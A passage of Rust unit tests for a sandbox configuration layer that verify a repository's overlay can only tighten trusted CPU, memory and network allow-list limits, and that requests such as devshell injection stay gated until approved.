        // request tightens it.
        let trusted = SandboxLimits {
            cpu_total: Some("off".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu_total: Some("8".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let tightened = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert!(events.is_empty(), "{events:?}");
        assert_eq!(tightened.cpu_total.as_deref(), Some("8"));
    }

    /// HUNT2-sec-core-22 review: `parse_cpu_millis` truncates a positive
    /// sub-millicore trusted ceiling (`0.0005` cores -> `0.05%` downstream) to
    /// zero, which must not be mistaken for a disabled cap. A granted
    /// aggregate CPU value must also stay inside the range downstream
    /// `resolve_cpu_total` can represent, not silently resolve to no quota.
    #[test]
    fn repo_cpu_total_retains_submillicore_ceiling_and_rejects_unrepresentable_grants() {
        let trusted = SandboxLimits {
            cpu_total: Some("0.0005".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu_total: Some("8".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.cpu_total.as_deref(), Some("0.0005"));
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0].key, "sandbox.limits.cpu_total");
        assert!(events[0].granted.is_null());
        assert!(events[0].reason.contains("cannot be compared"));
        assert_eq!(
            crate::sandbox_cpucap::resolve_cpu_total("0.0005", 8).as_deref(),
            Some("0.05%")
        );

        // A repo may tighten an explicitly disabled cap, but only to a value
        // the cap builder can represent; `99999999` cores exceeds systemd's
        // quota range and would resolve to no cap at all.
        let disabled = SandboxLimits {
            cpu_total: Some("off".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu_total: Some("99999999".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&request, &disabled, &mut events, TrustLevel::Repo);
        assert_eq!(kept.cpu_total.as_deref(), Some("off"));
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0].key, "sandbox.limits.cpu_total");
        assert!(events[0].granted.is_null());
        assert!(events[0].reason.contains("can represent"), "{events:?}");
        assert!(crate::sandbox_cpucap::resolve_cpu_total("99999999", 8).is_none());

        // A large but representable value is still granted and resolves.
        let request = SandboxLimits {
            cpu_total: Some("200000".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let granted = clamp_limits(&request, &disabled, &mut events, TrustLevel::Repo);
        assert!(events.is_empty(), "{events:?}");
        assert_eq!(granted.cpu_total.as_deref(), Some("200000"));
        assert!(
            crate::sandbox_cpucap::resolve_cpu_total(granted.cpu_total.as_deref().unwrap(), 8)
                .is_some()
        );

        // An unparseable explicit non-auto ceiling gets a generic comparison
        // denial, not the host-derived (auto) explanation.
        let trusted = SandboxLimits {
            cpu_total: Some("2e0".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.cpu_total.as_deref(), Some("2e0"));
        assert_eq!(events.len(), 1, "{events:?}");
        assert!(events[0].granted.is_null());
        assert!(events[0].reason.contains("cannot be compared"));
        assert!(!events[0].reason.contains("auto"), "{events:?}");
    }

    /// HUNT2-sec-core-22: the clamp parsers accept spellings the systemd cap
    /// builder drops as junk (`500m` cores, `1.5` / `512b` bytes). Granting the
    /// raw string replaced a trusted cap with a value that resolved to no cap
    /// at all, so granted values are normalized to what downstream parses.
    #[test]
    fn granted_repo_aggregate_limits_stay_enforceable_downstream() {
        use crate::sandbox_cpucap::{
            resolve_cpu_total, resolve_memory_high, resolve_memory_swap, resolve_memory_swap_total,
            resolve_memory_total,
        };
        let trusted = SandboxLimits {
            cpu_total: Some("4".into()),
            memory_total: Some("8g".into()),
            memory_high: Some("3g".into()),
            memory_swap: Some("2g".into()),
            memory_swap_total: Some("4g".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu_total: Some("500m".into()),
            memory_total: Some("1024b".into()),
            memory_high: Some("2048b".into()),
            memory_swap: Some("1.5".into()),
            memory_swap_total: Some("4096b".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let granted = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert!(events.is_empty(), "{events:?}");
        assert_eq!(granted.cpu_total.as_deref(), Some("0.5"));
        assert_eq!(granted.memory_total.as_deref(), Some("1024"));
        assert_eq!(granted.memory_high.as_deref(), Some("2048"));
        assert_eq!(granted.memory_swap.as_deref(), Some("1"));
        assert_eq!(granted.memory_swap_total.as_deref(), Some("4096"));

        // Every granted value still resolves to a real cap.
        assert_eq!(
            resolve_cpu_total(granted.cpu_total.as_deref().unwrap(), 8).as_deref(),
            Some("50%")
        );
        assert_eq!(
            resolve_memory_total(granted.memory_total.as_deref().unwrap()).as_deref(),
            Some("1024")
        );
        let spec_limits = crate::sandbox::SandboxLimits::from(&granted);
        assert_eq!(resolve_memory_high(&spec_limits).as_deref(), Some("2048"));
        assert_eq!(resolve_memory_swap(&spec_limits).as_deref(), Some("1"));
        assert_eq!(
            resolve_memory_swap_total(granted.memory_swap_total.as_deref().unwrap()).as_deref(),
            Some("4096")
        );
    }

    /// HUNT2-sec-core-22: a repo entry is a pattern, not a name. A bare
    /// `x.com` (apex + every subdomain) used to pass an exact `=x.com` ceiling
    /// because the *name* `x.com` matches it, widening the trusted list.
    #[test]
    fn hostile_repo_cannot_widen_an_exact_host_ceiling_to_its_subtree() {
        let mut trusted = base();
        trusted.network_allow = vec!["=pages.example".into(), "*.cdn.example".into()];
        let mut request = overlay();
        request.network_allow = Some(vec![
            "pages.example".into(),
            "*.pages.example".into(),
            "cdn.example".into(),
            "=pages.example".into(),
            "img.cdn.example".into(),
            "=a.cdn.example".into(),
        ]);
        let resolved = classify_repo_overlay(request, &trusted, &Approvals::deny_all());
        assert_eq!(
            resolved.sanctioned.network_allow,
            Some(vec![
                "=pages.example".into(),
                "img.cdn.example".into(),
                "=a.cdn.example".into(),
            ])
        );
        for denied in ["pages.example", "*.pages.example", "cdn.example"] {
            assert!(
                resolved.events.iter().any(|event| {
                    event.key == "sandbox.network_allow"
                        && event.requested == json!(denied)
                        && event.granted.is_null()
                }),
                "{denied} must be denied"
            );
        }
    }

    /// HUNT2-sec-core-22: an empty allow list means "allow everything", so a
    /// repo `env =` hint naming an env that empties a trusted allow list is the
    /// widest possible change and must be ignored like any other weakening.
    #[test]
    fn repo_env_hint_emptying_the_trusted_allow_list_is_ignored() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                network = "allowlist"
                network_allow = ["crates.io"]
                isolation_floor = "off"
                on_floor_miss = "degrade"
                backend_chain = ["podman"]
                [env.open.sandbox]
                network_allow = []
            "#,
            "open",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(env.name, "default");
        assert_eq!(env.sandbox.network_allow, vec!["crates.io".to_string()]);
        assert!(
            resolved.events.iter().any(|event| {
                event.key == "env" && event.reason.contains("sandbox.network_allow")
            })
        );

        // The user picking that env for the worktree is still honoured.
        let (env, _) = resolve_fixture(repo.path(), &cfg, Some("open"));
        assert_eq!(env.name, "open");
        assert!(env.sandbox.network_allow.is_empty());
    }

    #[test]
    fn repo_inject_devshell_request_is_gated_until_approved() {
        let request = SandboxOverlay {
            inject_devshell: Some(true),
            ..overlay()
        };
        let denied = classify_repo_overlay(request.clone(), &base(), &Approvals::deny_all());
        assert_eq!(denied.sanctioned.inject_devshell, None);
        assert_eq!(denied.pending.len(), 1);
        assert_eq!(denied.pending[0].key, "sandbox.inject_devshell");

        let approvals =
            Approvals::from_canonical(denied.pending.iter().map(GatedRequest::canonical));
        let approved = classify_repo_overlay(request, &base(), &approvals);
        assert_eq!(approved.sanctioned.inject_devshell, Some(true));
        assert!(approved.pending.is_empty());
    }

    #[test]
    fn repo_inject_devshell_false_is_allowed_without_approval() {
        let denied = classify_repo_overlay(
            SandboxOverlay {
                inject_devshell: Some(false),
                ..overlay()
            },
            &base(),
            &Approvals::deny_all(),
        );
        assert_eq!(denied.sanctioned.inject_devshell, Some(false));
        assert!(denied.pending.is_empty());
    }
}
